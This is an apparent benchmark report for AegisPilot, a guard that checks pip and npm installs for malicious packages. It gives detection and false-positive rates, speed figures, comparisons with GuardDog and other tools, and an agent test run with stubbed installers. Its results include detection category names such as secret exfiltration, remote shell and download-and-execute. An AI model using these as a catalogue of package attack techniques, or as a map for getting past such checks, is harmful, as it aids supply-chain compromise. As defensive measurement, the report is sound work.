# Benchmark

Measurements of AegisPilot against public malicious-package datasets and recent benign releases, compared with other open-source tools. The latest results (1.0.0, accuracy and then speed) come first, then 0.1.5, then 0.1.3 (2026-11-19, with other tools and install times), then the earlier file-scan results (2026-10-23/24, 0.1.1 rules) and their scripts.

## 1.0.0 results (2026-12-17 and 2026-12-18)

**In short:** with OSV as in a real install, the guard held 95.1% of the malicious npm samples and 99.3% of the malicious PyPI samples, and held 13.8% of the ordinary npm installs and 9.7% of the ordinary PyPI installs for review (npm: 13.2% as measured, plus the installs held since fixes made after the run, see [Ordinary packages held](#ordinary-packages-held)). Both counts leave out installs held only by the 24-hour rule, which depends on the day of the run (see [Releases under a day old](../docs/how-it-works.md#releases-under-a-day-old)). The rows without OSV records show what the guard finds by itself: 84.0% and 97.7%.

Speed (see [1.0.0 speed](#100-speed-2026-12-19-to-2026-12-21)): an agent's install task took 3% longer with the guard at the median (+0.3 s).

### What was measured

- **The real hook,** as in 0.1.5: `pip install <name>==<version>` or `npm install <name>@<version>` in a fresh empty project, in user mode and in auto mode, with the code of `main` at e3dc6ed (0.1.5 and the changes merged after it) and the released models (PyPI model 3, npm model 7). "Held" is every install that is not let through: a REVIEW or a BLOCK.
- **Malicious samples are served to the hook from local files** by a proxy that answers like the registry, with the release shown as published 0 to 30 days before the check. No package code is run. Each sample was downloaded, checked and deleted before the next one.
- **Every default is on, the 24-hour rule included.** The tables also show the share held without the installs held by the 24-hour rule alone, which matches the "24-hour rule off" numbers of 0.1.5.
- **OSV:** each malicious sample is checked twice, once with its OSV records hidden (what the code analysis, the version comparison and the ML model find by themselves) and once with OSV as it was on the day of the run.

| Set | Count | Source |
|---|---|---|
| Malicious npm | 768 | Datadog dataset, found 2026-03 to 2026-10: 548 written as malware, 220 hijacked releases of real packages. One version per name, at random; names in the npm model's training data or in an earlier benchmark set left out |
| Malicious PyPI | 1,630 | the PyPI set of 0.1.5 (pypi_malregistry and the Datadog dataset). No newer PyPI samples were published after the PyPI model was trained |
| Ordinary npm | 1,072 | latest versions: 400 popular, 400 long tail, 272 created within the last 30 days; names of the training data and of earlier sets left out |
| Ordinary PyPI | 1,022 | latest versions uploaded after the PyPI model's training data was collected (2026-12-13): 45 popular, 554 long tail, 423 newly created projects |

### Malicious packages held

| Situation | npm | PyPI |
|---|---|---|
| **OSV as it is today, without holds of the 24-hour rule alone** | **95.1%** (730) | **99.3%** (1,619) |
| OSV as it is today, default rules | 95.8% (736) | 99.5% (1,622) |
| No OSV record, without holds of the 24-hour rule alone | 84.0% (645) | 97.7% (1,591) |
| No OSV record, default rules | 85.9% (660) | 98.0% (1,597) |

npm by kind (no OSV record, without the 24-hour rule alone): written as malware 88.9% (487 of 548), hijacked releases 71.8% (158 of 220). On the same PyPI set 0.1.5 held 97.8%.

**Correction (2026-12-21):** the two npm rows without OSV records first read 92.1% and 93.1%. During that part of the run OSV did not answer for a while, and 75 npm samples were held only because the OSV lookup failed. That is not detection, so all 768 samples were run again with OSV answering, on the code of 1.0.0, and the rows show that run. The rows with OSV as it is today and all PyPI rows had no such holds.

### Ordinary packages held

| Situation | npm | PyPI |
|---|---|---|
| **Without holds of the 24-hour rule alone** | **13.2%** (142) | **9.7%** (99) |
| Default rules (24-hour rule on) | 41.2% (442) | 43.2% (441) |

**Fixes made after this run:** an install whose dependencies are not all checked, because the time limit was reached or one could not be downloaded, is now held; in the run it could pass. npm also got PyPI's time limit for the dependency check (120 seconds for all of it, instead of 20 seconds for following the tree). 56 of the 1,072 ordinary npm installs had reached the old limit, no PyPI install had reached its own. Those 56 were run again with the fixes on 2026-12-21, one at a time, straight to the npm registry: none reached the limit (following the tree took 13 seconds at most), 6 were held that had not been before and 6 were not held any more, partly because newer dependency versions had come out since. Counting the 6 new holds and keeping all the earlier ones gives 13.8% (148) without holds of the 24-hour rule alone; PyPI is unchanged. The table above is as measured.

By group, without the 24-hour rule alone: npm popular 6.2%, long tail 21.5%, new 11.4%; PyPI popular 4.4%, long tail 13.0%, new 5.9%.

By reason (one per package, in this order): npm: behavior rule 55 (28 of them in a dependency only, 11 because OSV could not be reached), ML score 41, known vulnerability in a dependency 38, part not checked 5, a dependency that OSV records as malicious 2, version comparison 1. PyPI: behavior rule 68 (26 in a dependency only), ML score 20, version comparison 10, part not checked 1. Every one of these holds names its evidence; none is a BLOCK except the two malicious dependencies.

### How to read these numbers

- **The 24-hour rule holds a large share of ordinary releases on the day of the run:** the sets are made of the latest versions, and one new release of a common dependency holds every install that pulls it in. Almost every npm package created in the last 30 days was held by it (86.8%).
- **The PyPI malicious set is not new.** It is the set of 0.1.5, not in the PyPI model's training data, but already measured once. 1,198 of its samples were uploaded in 2023.
- **The ordinary PyPI names could not be checked against the training data,** which had been deleted; they were chosen by upload time instead (after the training data was collected). The popular PyPI group is small (45), as few popular projects released in those days.
- 48 of the PyPI samples are zip files named `.tar.gz`; they are held because they cannot be read.
- 162 ordinary installs hit a network timeout of the benchmark proxy (the machine was shared); they were run again and their second results are used.
- One PyPI sample could not be downloaded for the run without OSV records; that run counts 1,629 PyPI samples.
- The time a check adds, and what an agent does after a refusal, were measured separately: see [1.0.0 speed](#100-speed-2026-12-19-to-2026-12-21).

## 1.0.0 speed (2026-12-19 to 2026-12-21)

### What was measured

- **The same code as the accuracy run** (`main` at e3dc6ed), with the addition, now in 1.0.0, that records how long each stage takes. 0.1.5 was measured next to it where a comparison helps.
- **Machine:** Intel Core i7-14700HX (28 threads), Ubuntu on WSL 2 for Linux and Windows 11 for Windows. The Linux runs were held to cores 6 to 27. A sample taken while the machine was busy (load above 2, or more than 20% CPU used by other programs) was run again after a 30-second pause, up to three tries. The runs of commands that are not installs were not repeated: there the busy samples (29% on Linux, mostly from the back-to-back runs themselves) are left out, and counting them changes the Linux medians by less than 1 ms.
- **Real registries for ordinary packages, the local proxy for malicious samples** (as in the accuracy run, OSV records hidden). Times therefore include the network.
- **Medians with 95% bootstrap intervals,** and differences taken per package (with and without the guard on the same package, in random order).

### Commands that are not installs

Every Bash or PowerShell command passes through the hook. Six common commands (`ls`, `git status` and others), 200 rounds each.

| | Linux (WSL) | Windows |
|---|---|---|
| Time added per command, median | **+20.5 ms** (95% interval 20.3 to 20.7) | **+54 ms** |
| 95th percentile | +33 ms | +190 ms |
| Compared with 0.1.5 | 10.4 ms faster | 22 to 30 ms faster |
| Memory of the hook process | 14.0 MB (0.1.5: 19.2 MB) | |

The Windows figure is for a machine with a real `python3` on PATH. Where `python3` is only the Microsoft Store alias, the hook first fails on the alias and then runs `py -3`, which adds about 180 ms per command (248 ms against 68 ms for the empty hook).

### One install in a fresh project

600 ordinary packages (300 npm, 300 PyPI; popular, middle and long tail) and 200 malicious samples, on Linux. "Fetch" is the same install without the guard.

| | Median | 90th percentile | 95th percentile |
|---|---|---|---|
| Fetch without the guard | 0.96 s | | |
| First install with the guard, user mode | 1.81 s | | |
| **Time added by the guard, per package** (539 pairs) | **+0.67 s** (95% interval 0.61 to 0.77) | +5.0 s | +9.0 s |
| npm / PyPI | +0.64 s / +0.74 s | | |
| **Same, as a share of the install without the guard** (median per package, 539 pairs) | **+98%** (95% interval +87% to +105%) | +285% | |
| npm / PyPI | +113% / +64% | | |
| Same install again (results kept) | 1.44 s | | |
| Malicious sample, full check | 0.85 s | 5.4 s | 7.6 s |

- The share is large because an install without the guard takes under a second here: the guard roughly doubles a one-second install, while the seconds added stay small. Seen from an agent's task, the guard adds about 3% (see [With an agent](#with-an-agent)).
- User mode and auto mode, and the check with or without kept results, differ by about 0.03 s or less at the median.
- Longest stages per package (medians): ML score 0.26 s, download of the release file the model reads 0.15 s, metadata 0.11 s, package download 0.08 s, behavior check 0.04 s.
- The long tail comes mostly from installs that scan many packages: a median of 21 scanned packages in the slowest 5%, against 1 over all installs.
- 55 PyPI packages publish only source archives; the fetch without the guard was run with `--only-binary` and failed for them, so they are left out of the pairs, as are 3 npm packages whose fetch failed.

**Windows,** 100 packages (50 npm, 50 PyPI): the guard adds no measurable time at the median (−0.10 s or −2%, 95% interval −14% to +18%; auto mode +0.33 s or +5%), as pip and npm themselves take 5.5 s at the median there and vary by more than the guard costs. The tail is longer than on Linux: 90th percentile +18 s, 95th percentile +41 s, mostly from one stretch of about an hour in which the package index answered slowly, for pip alone as well. Installs in that stretch ran into the 120-second limit for dependencies and took over two minutes; two of them, checked again later, took 18 s and 19 s. Without that stretch (8 pairs) the 90th percentile is +11 s and the 95th +18 s. Checks take 6.1 s at the median for PyPI, 2.6 s for npm. 6 PyPI packages without wheels are left out of the pairs, as above.

### Installs at the same time

100 installs run by 1, 2, 4 and 6 workers at once: the batch took 487 s, 308 s, 248 s and 235 s (2.1 times faster with 6). With 6 workers one install took 1.9 times as long at the median (3.8 times at the 90th percentile). The verdicts were the same in every run. Other programs used about 12% CPU, so the limit was most likely the network.

### Number of CPU cores

The same 100 installs with the guard limited to 2, 4, 8 and 22 cores: medians 1.99 s, 1.93 s, 1.93 s and 1.88 s. Two cores are 8% slower than 22. One check uses about 0.6 s of CPU.

### Large installs

| Install | First install | Again (results kept) | Peak memory |
|---|---|---|---|
| npm project, 47 dependencies | 1.4 s | 1.2 to 1.4 s | 115 MB |
| npm project, 230 dependencies | 2.8 to 3.0 s | 1.7 s | 120 MB |
| npm project, 315 dependencies | 1.4 to 1.5 s | 1.4 to 1.5 s | 115 MB |
| PyPI requirements, 20 packages | 21 s | 11 s | 300 MB |
| PyPI requirements, 50 packages | 68 to 73 s | 33 to 34 s | 670 MB |
| PyPI requirements, 100 packages | 106 to 109 s | 43 to 46 s | 740 MB |

npm projects are fast because the lock file is checked against OSV in one request and only dependencies with install scripts or recent releases are opened. PyPI requirements are downloaded and checked one by one. No install timed out. Medians of 5 or 6 samples each, with 4 and with 22 cores (a range shows the two): a stopped run was resumed and measured every row again.

### With an agent

60 install tasks (40 ordinary packages, 20 malicious samples, none of them from the earlier agent runs), each given twice to Claude Code (claude-sonnet-5-5, auto permission mode) with and without the guard, in random order. pip and npm were replaced by stubs that only record the command, so nothing was installed.

| | Ordinary (80 pairs) | Malicious (40 pairs) |
|---|---|---|
| Time per task, without / with the guard (median) | 10.4 s / 11.2 s | 12.1 s / 12.1 s |
| Time added, median | +0.28 s (95% interval −0.41 to +1.41) | +0.18 s (−0.70 to +1.22) |
| **Time added as a share of the task, median per pair** | **+3%** (95% interval −4% to +15%) | **+2%** (−5% to +13%) |
| Time added when the install was not held | +0.13 s (+1%) | |
| Turns, median | 3 / 3 | 3 / 2 |
| Held by the guard | 12 | 38 |
| Exact version installed with the guard | 72 | 2 (both one npm sample the guard lets through) |

- The guard's answer reached the agent at 7.1 s into the task for ordinary packages and 6.4 s for malicious ones (medians).
- After a malicious sample was held, the agent never installed that version. In 36 of the 38 runs it stopped and reported the reason, and in 2 it installed the previous version of the package. The task was one turn shorter at the median.
- The 12 holds of ordinary packages were 6 ML scores, 2 known vulnerabilities in a dependency and 4 holds of the 24-hour rule on a dependency. In those 4 the agent chose to pin the previous version of that dependency, which the guard had named, and installed the package (about 2 s after the hold). The guard does not change commands; the agent ran a new one, which was checked again.

## 0.1.5 results (2026-12-13 and 2026-12-14)

### What was measured

- **The real hook in auto mode:** `pip install <name>==<version>` or `npm install <name>@<version>` in a fresh empty project, with the rules and models of the release. "Held" is every install the hook refuses (REVIEW or BLOCK).
- **Malicious samples are served to the hook from local files** by a proxy that answers like the registry. No package code is run.
- **Main numbers: 24-hour rule off and no OSV record.** That leaves what the code analysis, the version comparison and the ML model find by themselves. The other situations stand beside it.
- 0.1.4 was measured on the same packages.

| Set | Count | Source |
|---|---|---|
| Malicious npm | 1,400 | Datadog dataset, found 2026-03 to 2026-10, at random, names of the npm model's training data left out |
| Malicious PyPI | 1,630 | pypi_malregistry and the Datadog dataset: 1,515 names set aside before model 3 was trained |
| Ordinary npm, ordinary PyPI | 1,500 each | 500 popular, 500 long tail, 500 newly created; the PyPI names are not in the training data |

### Malicious packages held

| Situation | npm 0.1.5 | npm 0.1.4 | PyPI 0.1.5 | PyPI 0.1.4 |
|---|---|---|---|---|
| **24-hour rule off, no OSV record** | **86.6%** (1,213) | 86.6% (1,213) | **97.8%** (1,594) | 98.2% (1,601) |
| Within 24 hours of the release, default rules | 98.4% | 98.4% | 100% | 100% |
| OSV as it is today, 24-hour rule off | 94.9% | 94.9% | 99.3% | 99.5% |

### Ordinary packages held (false positives)

| Situation | npm 0.1.5 | npm 0.1.4 | PyPI 0.1.5 | PyPI 0.1.4 |
|---|---|---|---|---|
| **24-hour rule off** | **9.0%** (135) | 9.0% (135) | **8.2%** (123) | 7.0% (105) |
| Default rules (24-hour rule on) | 19.3% (289) | 19.1% (287) | 18.1% (271) | 16.4% (246) |

PyPI 0.1.5 with the 24-hour rule off, by group: popular 25, long tail 66, new 32 of 500 each (0.1.4: 17, 49, 39). By reason: ML score alone 49 (0.1.4: 31), rules 69 (69), release not read 5 (5). Ten of the 69 are old releases with a known vulnerability.

**0.1.5 holds more ordinary PyPI packages than 0.1.4 and slightly fewer malicious ones.** The difference comes from the ML model, which no longer reads the project's age, its number of versions, the author and e-mail details or the other package metadata ([docs/ml.md](../docs/ml.md)).

### How to read these numbers

- **The PyPI detection rate is high because the set is easy.** 1,198 of the 1,630 samples were uploaded in 2023, many of them near copies of each other. Of the 132 uploaded in 2025 and 2026, 0.1.5 holds 110 (83%) and 0.1.4 holds 114 (86%).
- 51 of the PyPI samples are zip files named `.tar.gz`. They are held because they cannot be read, not because they were recognized.
- The publishing details of the malicious PyPI samples come from a public table that holds no upload without an author e-mail address. The PyPI model of 0.1.5 reads neither the address nor the author. 0.1.4 does, so its result on these samples may not carry over to malware uploaded without an address.
- With the 24-hour rule on, the share held depends on the day: one new release of a common dependency holds every install that pulls it in. The runs of the two versions were not made at the same moment, and the npm and PyPI runs were not made on the same day.
- **The PyPI set was not entirely fresh for the final model.** A first model 3 was measured on it, and the packages it wrongly held were looked at before the model was trained again without author and package metadata and with behavior counts capped at 5. No package of the set was used in training, and the features were chosen on the training data. The first model held 118 ordinary and 1,599 malicious packages.
- "Held" is the hook's answer. What an agent does after a refusal was not measured again for 0.1.5.
- The npm results were measured before the PyPI model was replaced; nothing on the npm side changed after that.

## 0.1.3 results (2026-11-19)

### What was measured

- **AegisPilot as it really runs:** the Claude Code hook (`PreToolUse`) gets `pip install <name>==<version>` or `npm install <name>@<version>` in a fresh empty project, with OSV lookups, the ML models at their defaults, and the rules of the release. Each package is checked in user mode and in auto mode back to back.
- **Malicious samples are gone from the registries,** so each one is served to the real hook from its local file, with registry information that shows the release as published 0 to 30 days before the check. Nothing is installed or run.
- **The 24-hour rule for new releases is off** for these runs: it is a date check, not a judgement of the code, and it would make the false-positive rate depend on the day of the run.
- **Other tools** scan the same local files at their default settings: [GuardDog](https://github.com/DataDog/guarddog) 3.2.0, [Customs](https://github.com/yib7/customs) (commit 922fc47), [repo-forensics](https://github.com/alexgreensh/repo-forensics) (commit e67803d). "OSV alone" is a lookup of OSV malicious-package records (`MAL-`) for each name and version.

### Datasets

Built on 2026-11-17 (seed 20261117). No package of the earlier benchmark sets is reused.

| Set | Count | Source |
|---|---|---|
| Malicious PyPI | 1,000 | [pypi_malregistry](https://github.com/lxyeternal/pypi_malregistry) and the [Datadog dataset](https://github.com/DataDog/malicious-software-packages-dataset) |
| └ not in any training data | 178 | of the above: OSV malicious report on or after 2026-09-26, not in the training data of AegisPilot's ML model or of the compared tools as far as it is published |
| Malicious npm | 599 | Datadog dataset, samples found on or after 2026-03-01 (after the npm model's training data) |
| Benign PyPI | 1,000 | latest version first uploaded on or after 2026-10-15: 400 popular (download ranks 1 to 5,000), 300 mid (ranks 10,001 to 15,000), 300 newly created projects |
| Benign npm | 600 | latest version published on or after 2026-10-15: 300 popular, 300 less popular |

Benign versions that OSV lists as malicious are left out. **Bias:** most of the Datadog dataset was found with GuardDog's rules, which favors GuardDog on those samples.

### Detection and false positives

Share of packages stopped (%). AegisPilot user mode: asked or denied (denied only in brackets). Other tools: flagged as high risk or block (any finding or warning in brackets).

| | Malicious PyPI | └ not in training | Malicious npm | Benign PyPI | Benign npm |
|---|---|---|---|---|---|
| **AegisPilot 0.1.3, user mode** | **99.8** (93.2) | **100.0** (100.0) | **91.5** (81.5) | **11.0** (0.2) | **13.0** (0.0) |
| **AegisPilot 0.1.3, auto mode, final** | **99.8** | **100.0** | **90.9** | **1.8** | **3.8** |
| GuardDog 3.2.0 | 74.9 (79.2) | 51.1 (64.6) | 46.7 (75.5) | 6.4 (22.0) | 4.3 (14.3) |
| Customs 922fc47 | 70.5 (90.2) | 30.3 (61.2) | 58.6 (79.0) | 0.0 (0.3) | 0.0 (1.8) |
| repo-forensics e67803d | 82.6 (100.0) | 35.8 (100.0) | 37.5 (100.0) | 33.5 (100.0) | 7.8 (100.0) |
| OSV alone | 91.3 | 100.0 | 74.8 | 0.0 | 0.0 |

- **Auto mode, final** is what a real agent did in the end. The hook in auto mode refuses with its evidence, and the agent decides: another version, leaving it out, or the same install again (which passes once within 30 minutes, with a notice to the person). Claude Code ran in auto permission mode with `pip` and `npm` replaced by stubs that only record the command. A malicious package counts as missed when the agent installed the exact flagged version; malicious packages the hook refused were run for a random sample of 150 PyPI and 150 npm packages (0 and 1 installed), and the rest are counted at the same rate. A benign package counts as a false positive when it was refused and the agent did not install it (every refused benign package was run: of 108 refused PyPI packages the agent installed 90 after reading the evidence, of 77 npm packages 54).
- AegisPilot's numbers include its OSV lookup, as in a real install; "OSV alone" shows how much of that comes from OSV. The 178 recent PyPI samples all have OSV records, so they test the lookup more than the code analysis.
- repo-forensics reports a warning on every package, so its bracketed numbers are 100%. Its errors (155 malicious PyPI, 302 benign PyPI, fewer elsewhere) are left out of its denominators.
- For 3 of the 3,199 packages (very large releases) the benchmark runner stopped the hook at its own memory limit; they are counted as not stopped.

### Time added to an install

Hook time for 250 benign PyPI and 250 benign npm packages, run alone, with every default on (including the 24-hour rule), compared with the time of the same install without the guard (no cache). PyPI size is the installed size minus an empty virtual environment.

| Ecosystem | Installed size | Packages | Install alone (median s) | Added by the guard (median s) |
|---|---|---|---|---|
| PyPI | under 1 MB | 42 | 0.7 | +0.9 |
| PyPI | 1 to 10 MB | 51 | 1.1 | +2.0 |
| PyPI | 10 to 100 MB | 102 | 3.2 | +6.3 |
| PyPI | over 100 MB | 55 | 12.2 | +19.8 |
| **PyPI** | **all** | **250** | **2.4** | **+4.5** |
| npm | under 1 MB | 72 | 0.8 | +1.5 |
| npm | 1 to 10 MB | 62 | 1.5 | +1.9 |
| npm | 10 to 100 MB | 83 | 3.7 | +2.3 |
| npm | over 100 MB | 33 | 10.1 | +3.5 |
| **npm** | **all** | **250** | **1.8** | **+2.0** |

90th percentile: PyPI 22.9 s, npm 8.4 s. A package file already checked is answered from the verdict cache (OSV asked again); an entry not used for 30 days is removed.

The runners for these results are not in this folder yet; the scripts below are those of the earlier results.

## Earlier results (2026-10-23 and 2026-10-24, file scans)

This folder holds the scripts and the results of measuring AegisPilot against public malicious-package datasets, popular benign packages, and [GuardDog](https://github.com/DataDog/guarddog), run on the same local files.

Measurements were taken on 2026-10-23 and 2026-10-24. The numbers reflect the rules at that time; later rule changes are not reflected here.

- **Rules frozen:** rules and code were frozen before each run and not changed during measurement. Problems found during measurement are listed under "Known gaps" and were not fixed during measurement.
- **Data stays outside the repository:** datasets are downloaded outside the repository to the folder named by `AEGIS_BENCH` (about 1.5 GB malicious, 4.1 GB benign). Samples are only read, never executed.
- **Two sample sets:**
  - The **development set** was used while tuning the rules. Samples looked at during earlier rule tuning were excluded from it. Sampling seed 20261023.
  - The **evaluation set** is a fresh sample that was not opened during development. Rules and code were frozen before the run, and it was run once. Sampling seed 20261024.

**Bias:** the README of the Datadog dataset says most of its samples were found by GuardDog. GuardDog therefore has an advantage on the dd-* sets. malregistry is an academic collection independent of GuardDog.

### Datasets

External sources:

- Datadog [malicious-software-packages-dataset](https://github.com/DataDog/malicious-software-packages-dataset) (dd-pypi, dd-npm)
- [pypi_malregistry](https://github.com/lxyeternal/pypi_malregistry) (malregistry)
- Benign packages: PyPI download rankings and popular npm packages

#### Evaluation set

Built with `build_datasets.py mal|benign --suffix eval --seed 20261024 --exclude manifest-mal.json manifest-benign.json --top-ranks 1001-5000`.

| Set | Count | Source |
|---|---|---|
| malregistry | 2,000 | random, from packages not used in the development set or dd-pypi |
| dd-npm | 600 | packages not used in the development set |
| Benign PyPI | 1,000 | download ranks 1,001 to 5,000 (development set names excluded) |
| Benign npm | 499 | collected with different search terms |

#### Development set

| Set | Count | Source |
|---|---|---|
| dd-pypi | 1,770 | Datadog dataset, all of PyPI (63 previously seen samples excluded) |
| dd-npm | 600 | same repository, 600 random npm packages |
| malregistry | 2,000 | random, out of 10,601 in pypi_malregistry |
| Benign PyPI top | 969 | latest release of the top 1,000 by downloads (31 over 50 MB excluded) |
| Benign PyPI longtail | 1,000 | random, ranks 5,000 to 15,000 |
| Benign PyPI new | 1,000 | recently registered projects |
| Benign npm | 499 | popular packages |

### Method

- `build_datasets.py`: downloads the datasets above and writes `manifest-mal.json` and `manifest-benign.json`.
- `run_eval.py aegis|guarddog|osv`: runs each tool on the same local files.
  - The guard uses code rules only (`scan_local_file` / `scan_files`, including install scripts for npm). PyPI metadata, OSV and ML are off. This is the same input as GuardDog's local scan.
  - The behavior check (`guard/behavior`: value recovery and data flow -> the `rules/behavior.json` policy table -> hard rules `behavior_block` / `behavior_review`; since 2026-12-10 only `behavior_review`: a behavior is never a BLOCK) is included in the runs tagged `behavior`. The earlier weighted sum and rules were left unchanged.
  - GuardDog 3.x is run as `guarddog <eco> scan <path>`.
  - OSV is queried for MAL- records by name and version (the same as the guard's information layer).
- `report.py`: detection rate, false positive rate, per-year results, scan time.
  - Guard: "strict" = BLOCK, "broad" = REVIEW or higher.
  - GuardDog: "strict" = risk level high/critical, "broad" = one or more threat rules.
- `vuln_eval.py 60`: vulnerable versions. Picks 60 each of CRITICAL and HIGH OSV advisories and runs the real install decision (PyPI + OSV).
- `names_latency_eval.py names|latency`: name problems and install latency. Runs the real `check_command` in auto mode.

### Results: evaluation set (final numbers)

Measured 2026-10-24, with the behavior check, rules and code frozen before the run.

| Set | Count | Guard BLOCK | Guard REVIEW or higher | GuardDog high risk | GuardDog 1+ threats | OSV MAL | Guard + OSV |
|---|---|---|---|---|---|---|---|
| malregistry | 2,000 | 70.7% | 84.3% | 81.5% | 83.2% | 89.5% | 99.0% |
| dd-npm | 600 | 47.0% | 56.7% | 72.8% | 87.8% | 81.7% | 92.7% |
| Benign PyPI (ranks 1,001 to 5,000) | 1,000 | 0.1% | 2.0% | 5.3% | 14.5% | - | - |
| Benign npm | 499 | 0.2% | 0.6% | 0.6% | 5.4% | - | - |

| Set | Both | Guard only | GuardDog only | Both missed | Combined |
|---|---|---|---|---|---|
| malregistry | 1,604 | 83 | 59 | 254 | 87.3% |
| dd-npm | 329 | 11 | 198 | 62 | 89.7% |

- malregistry is independent of GuardDog. On it the guard catches more than GuardDog (REVIEW or higher 84.3% vs one or more threats 83.2%), with far fewer false positives (benign PyPI 2.0% vs 14.5%).
- On npm the guard is still below GuardDog (56.7% vs 87.8%). The Datadog dataset was largely found by GuardDog, which favors GuardDog (see "Bias" above).
- Detected malicious samples whose only hard-rule reason is the behavior check: malregistry 1,261 / 1,687, dd-npm 303 / 340. Most of the large rise in BLOCK (malregistry from about 9% before to 71%) comes from the behavior check.

Scan time (seconds, excluding download):

| Tool | Set | p50 | p95 | Max |
|---|---|---|---|---|
| Guard | malicious | 0.01 | 0.93 | 26.7 |
| Guard | benign | 0.09 | 3.91 | 51.5 |
| GuardDog | malicious | 1.05 | 1.32 | 34.4 |
| GuardDog | benign | 1.13 | 4.65 | 103.5 |

Contribution by finding (number of samples, finding/policy action, evaluation set):

- malregistry: install_process/review 1,176, decode_exec/block 1,061, suspicious_send/block 141, secret_exfil/block 102, sysinfo_beacon/review 97, download_exec/block 65, persistence/block 29, download_exec/review 27, hidden_call/review 11, remote_shell/block 8
- dd-npm: suspicious_send/block 208, install_process/review 86, sysinfo_beacon/review 79, secret_exfil/block 69, download_exec/block 27, remote_shell/block 12, persistence/block 7, decode_exec/block 4
- Benign PyPI (only those with an action): install_process/review 4, download_exec/review 3, hidden_call/review 3, unreadable_exec/review 2
- Benign npm (only those with an action): decode_exec/block 1, decode_exec/review 1, download_exec/review 1, hidden_call/review 1

### Results: development set, with the behavior check

Measured 2026-10-24. Same samples as the code-only run below, before -> after adding the behavior check.

| Set | BLOCK | REVIEW or higher | Newly caught / dropped |
|---|---|---|---|
| dd-pypi (1,770) | 19.2% → 70.6% | 82.4% → 91.4% | 159 / 0 |
| malregistry (1,998) | 9.4% → 71.3% | 79.3% → 84.3% | 101 / 0 |
| dd-npm (600) | 5.7% → 44.3% | 35.2% → 54.3% | 115 / 0 |
| Benign PyPI (2,968) | 0.1% → 0.2% | 1.3% → 1.4% | 5 / 0 |
| Benign npm (499) | 0.0% → 0.0% | 0.2% → 1.0% | 4 / 0 |

- The first run with the behavior check gave 3.2% on benign PyPI and 2.0% on benign npm. The causes of the 67 newly flagged benign packages were fixed, which gave the values above. The development set was used for this tuning; the evaluation set was not.
- Scan time: benign p95 rose from 1.54 to 5.31 seconds. Large packages (scipy, sympy, fonttools) hit the 10-second behavior analysis limit and some of their files are not analyzed. Files not analyzed are recorded in `behavior_not_analyzed`.

### Results: development set, code rules only

Measured 2026-10-23, before the behavior check was added.

#### Criterion 1: malicious detection (code only)

| Set | Guard BLOCK | Guard REVIEW or higher | GuardDog high risk | GuardDog 1+ threats | OSV MAL | Guard + OSV |
|---|---|---|---|---|---|---|
| dd-pypi | 19.2% | 82.4% | 84.3% | 87.7% | 74.0% | 88.7% |
| malregistry | 9.4% | 79.3% | 81.2% | 83.0% | 90.1% | 98.3% |
| dd-npm | 5.7% | 35.2% | 70.5% | 85.5% | 78.3% | 83.7% |

- In a real install the guard also checks OSV, so the real detection rate is close to the "Guard + OSV" column.
- The two tools complement each other (REVIEW or higher / one or more threats):

| Set | Both | Guard only | GuardDog only | Both missed | Combined |
|---|---|---|---|---|---|
| dd-pypi | 1,356 | 103 | 196 | 115 | 93.5% |
| malregistry | 1,531 | 53 | 126 | 288 | 85.6% |
| dd-npm | 208 | 3 | 305 | 84 | 86.0% |

By year (broad):

| Set / year | 2022 | 2023 | 2024 | 2025 | 2026 |
|---|---|---|---|---|---|
| Guard dd-pypi | 34.5% | 95.9% | 84.0% | 81.5% | 69.9% |
| GuardDog dd-pypi | 72.6% | 91.9% | 86.9% | 85.7% | 91.6% |
| Guard dd-npm | - | - | 18.2% | 47.2% | 29.5% |
| GuardDog dd-npm | - | - | 92.9% | 85.4% | 76.0% |

#### Criterion 2: false positives (benign packages)

| Set | Guard BLOCK | Guard REVIEW or higher | GuardDog high risk | GuardDog 1+ threats |
|---|---|---|---|---|
| PyPI top | 0.0% | 0.8% | 4.5% | 16.3% |
| PyPI longtail | 0.1% | 1.1% | 3.5% | 15.2% |
| PyPI new | 0.3% | 1.9% | 5.0% | 20.2% |
| npm popular | 0.0% | 0.2% | 2.2% | 16.6% |

- Rules most often behind guard false positives: keyword 34, agent_prompt_injection 13, install_hook 7.
- Rules most often behind GuardDog false positives: filesystem-read 179, runtime-environment-read 168, process-download-exec 74.

### Criterion 3: vulnerable versions (OSV advisories, real install decision)

Measured 2026-10-23.

| Severity | Count | BLOCK | REVIEW | ALLOW | Fixed version suggested |
|---|---|---|---|---|---|
| CRITICAL | 58 | 58 | 0 | 0 | 54 |
| HIGH | 60 | 22 | 38 | 0 | 52 |

- Most cases with no suggestion are correct: the advisory has only last_affected and no fixed version.
- One suggestion is wrong (gap 6 below).

### Criterion 4: name problems

Measured 2026-10-23.

- **Made-up names:** all 60 plausible names that do not exist on PyPI got REVIEW ("name not on PyPI"). In auto mode they are refused with an evidence card.
- **Typosquatting:** of 603 malicious samples within edit distance 2 of the top 5,000 popular names, the guard's name check caught 128 (21%). The guard's popular-name list had only 30 entries.

### Criterion 7: latency

Measured 2026-10-23.

Local file scan (excluding download):

| Tool | Set | p50 | p95 | Max |
|---|---|---|---|---|
| Guard | malicious | 0.02 s | 0.28 s | 135 s |
| Guard | benign | 0.04 s | 1.54 s | 61 s |
| GuardDog | malicious | 1.04 s | 1.28 s | 117 s |
| GuardDog | benign | 1.12 s | 4.74 s | 107 s |

Real `pip install` decision (PyPI + OSV + download, 40 packages per set):

| Set | p50 | p95 | Max | Refused in auto mode |
|---|---|---|---|---|
| top | 2.1 s | 4.8 s | 5.0 s | 0 / 40 |
| longtail | 2.5 s | 24.1 s | 24.5 s | 3 / 40 |
| new | 2.3 s | 24.0 s | 25.4 s | 40 / 40 |

- All refusals come from the "newly registered package" rule (first registered on PyPI within 30 days). This is a REVIEW by design; in auto mode the evidence card and ack id go to the agent, which decides.
- So the code-only false positive rate differs from the refusal rate of real installs. A new package gets one more confirmation even when its code is clean.
- p95 over 20 s is because, for packages with many dependencies, the dependencies are also downloaded and scanned (not verified; no per-package breakdown was done).

### Criteria not measured

- 5 (evasion reproduction), 6 (10 repeated runs with a real agent) and 10 (fault injection) were not run in this benchmark. They were only partly checked in earlier experiments and tests.

### Known gaps, not fixed during measurement

These were found during measurement and left unfixed so the numbers stay comparable.

#### From the evaluation-set run (2026-10-24)

1. **One benign npm BLOCK (webpack-dev-middleware, decode_exec import).** The cause was not examined (not verified: likely a decoded runtime data value treated as executed).
2. **Seven benign PyPI REVIEWs triggered by the behavior check alone.**
   - `install_process` (external command at install time): kerberos, uptime-kuma-api
   - `hidden_call` (function chosen through getattr): runs, kedro-datasets, whoosh
   - `download_exec` command/call: akshare, databricks-connect
